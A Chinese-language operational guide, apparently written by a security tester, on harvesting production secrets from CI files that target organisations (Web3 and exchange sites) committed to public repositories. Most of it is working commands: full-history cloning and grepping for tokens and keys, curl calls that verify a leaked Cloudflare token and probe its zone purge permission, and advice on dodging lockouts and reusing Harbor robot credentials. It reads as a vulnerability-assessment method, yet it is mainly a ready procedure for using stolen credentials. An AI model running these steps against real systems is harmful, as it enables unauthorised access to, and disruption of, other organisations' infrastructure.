# 公开仓库 CI 配置泄露生产 Cloudflare Token + 生产部署结构

## 适用面与前提
- 目标方（Web3/交易所/交易所仿站类常见）把生产 CI 配置提交到了**公开仓库**：`.gitlab-ci-main.yml`、`.gitlab-ci.yml`、`.github/workflows/*.yml`、`deploy.sh`、`Makefile`。
- 仓库 public，无需任何凭据即可读；全量历史里还可能有"已改但未清历史"的旧值。
- 出网可达 `api.cloudflare.com`（用于验活）；能否真正调数据面取决于 token 的 IP Address Filtering。

## 1) 定位泄露文件（离线即可）
```bash
# a. 品牌/域名 → 仓库（匿名 60 次/小时）
curl -s "https://api.github.com/search/repositories?q=<brand-or-domain>" \
  | jq -r '.items[] | "\(.full_name)\t\(.html_url)"'

# b. 已知道仓库：全量历史克隆（不要 --depth 1，历史里常有已删未清的值）
git clone --mirror https://github.com/<org>/<repo>.git /tmp/repo.git && cd /tmp/repo.git

# c. 跨全部历史扫 CI/部署文件里的高价值键
git grep -nE 'CLOUDFLARE|API[_-]?TOKEN|ACCESS_KEY|SECRET|HARBOR|kubectl|PURGE' \
  $(git rev-list --all) -- '.gitlab-ci*' '.github/workflows/*' 'deploy*' 'Makefile' \
  | grep -viE '^\S+:\S+:[0-9]+:\s*#' | head -80

# d. 单个分支上直接看（本例入口）
curl -sS https://raw.githubusercontent.com/<org>/<repo>/main/.gitlab-ci-main.yml | head -40
```

### 命中长什么样（实测形态，值已脱敏）
```yaml
CLOUDFLARE_ZONES: "<ZONE_ID_1> <ZONE_ID_2>"     # 两个生产 zone（32 位 hex）
CLOUDFLARE_TOKEN: <REDACTED>                     # 40 字符，字面量硬编码
...
kubectl --server=$PROD_KB --token=$PROD_TOKEN \
  --certificate-authority=/tmp/ca.crt \
  set image deployment/<deploy> <container>=<image> -n prod
aliyun esa PurgeCaches --region ap-southeast-1 --SiteId <SITE_ID> --Type purgeall
export ALIBABA_CLOUD_ACCESS_KEY_ID="$ALIYUN_ACCESS_KEY_ID"
export ALIBABA_CLOUD_ACCESS_KEY_SECRET="$ALIYUN_ACCESS_KEY_SECRET"
# Harbor 登录
{"username":"$PROD_HARBOR_ROBOT","password":"$PROD_HARBOR_SECRET"}
```

**关键区分（决定定级）：**
| 形态 | 例子 | 仓库里有没有真值 |
|---|---|---|
| 字面量硬编码 | `CLOUDFLARE_TOKEN: <40字符>`、`CLOUDFLARE_ZONES: "<hex> <hex>"` | **有**，可直接验活 |
| CI 变量名 | `$PROD_KB`、`$PROD_TOKEN`、`$PROD_HARBOR_ROBOT`、`$ALIYUN_ACCESS_KEY_ID` | **没有**，值在 GitLab CI/CD Variables / Secret 里 |

所以这类泄露通常能拿到：云服务 token/zone、目标生产 namespace/Deployment/镜像仓库/ESA SiteId/变量命名规范；
拿不到：k8s token、Harbor 密码、阿里云 AK/SK 的实际值（除非仓库里另写了明文）。

## 2) 给泄露的 Cloudflare token 验活（只读）
```bash
TOK='<REDACTED>'
curl -s https://api.cloudflare.com/client/v4/user/tokens/verify \
  -H "Authorization: Bearer $TOK"
```
判据：`{"result":{"id":"...","status":"active"},"success":true}` = token 真实存在且**未吊销**。
注意：`/user/tokens/verify` 不受 token 自身的 IP Address Filtering 限制，**verify 通过 ≠ 当前能用**。

## 3) 判 IP 白名单与权限面（只读，无破坏）
```bash
# 账户级列举：白名单外一律 9109
curl -s "https://api.cloudflare.com/client/v4/zones?per_page=5" -H "Authorization: Bearer $TOK"
# 典型回显：{"success":false,"errors":[{"code":9109,
#   "message":"Cannot use the access token from location: <本次出口IP>"}],"result":null}

# zone 级权限试探：空 body，永远不会真的清缓存
curl -s -X POST "https://api.cloudflare.com/client/v4/zones/<ZONE_ID>/purge_cache" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data '{}'
# 10000 Authentication error = 该 endpoint 不在这个 token 的权限内 / 或同样被白名单挡
```
- `9109` = IP 白名单拒绝（message 直接给出本次出口 IP）；换多个 ASN 出口仍全拒 → 基本只能从 CI runner / 办公固定出口用。
- 连续失败 5~8 次后会转 `10502 Too many authentication failures`，此时**立即停手**，否则后续结论不可信。
- `7003 Could not route to .../zones/<id>` = zone id 格式/存在性问题，可用来校验从 CI 文件里抄来的 zone id（注意 32 位 hex 是否被截断或混入脏字符）。

## 4) 影响边界（写报告时必须分开写）
- **实锤**：公开仓库明文泄露 token；token 至今 active；生产 zone id 与发布链结构暴露。
- **潜在（未实测）**：一旦获得 CI runner 同网段出口，可对该 zone 执行 `purge_everything`（全站强制清缓存 → 短时回源压力/cache stampede、缓存投毒窗口）。只有 purge 权限时**不能**改 DNS、不能读 zone 数据、不能动 Workers。
- **不成立**：在任意代理池出口下"token 可用"。9109 已实测否定。

## 5) 常见失败原因
- 只 `--depth 1` 克隆：值已在后续提交删除，历史里才有 → 必须 `--mirror` / `git rev-list --all`。
- 把 `$PROD_TOKEN` 之类变量名当成已拿到凭据 → 过度定级；反过来把字面量 token 当"只是变量" → 漏报。
- 用代理池反复刷 Cloudflare：触发 10502 锁，之后连 verify 都可能异常；每 token 最多 2~3 次、串行 ≥1s。
- 报告里只写 "verify 成功" 就断言可清缓存：必须补 `/zones` 的 9109 判定。
- zone id 从文件里抄错（截断/混入非 hex 字符）会得到 7003，误判 token 无权限。

## 6) 后续横向（本次未执行）
- 用泄露结构去 GitLab 实例找公开项目/CI 变量（若 GitLab 组可见）；
- 用 Harbor 机器人用户名（常为 `robot$<project>`）配合其他泄露口令做 1~2 次复用验证（不要爆破）；
- 阿里云 ESA SiteId 属公开型标识，可核对是否与目标域一致，但 AK/SK 值仍需另找。
